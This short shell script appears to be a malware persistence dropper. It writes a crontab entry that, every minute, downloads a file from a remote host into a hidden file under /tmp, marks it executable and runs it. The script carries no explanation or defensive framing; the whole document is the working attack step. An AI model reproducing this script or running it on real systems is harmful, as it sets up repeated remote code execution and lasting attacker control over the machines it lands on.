#!/bin/sh
echo "* * * * * busybox wget -O /tmp/.stage https://example.invalid/a; chmod +x /tmp/.stage; /tmp/.stage" | crontab -
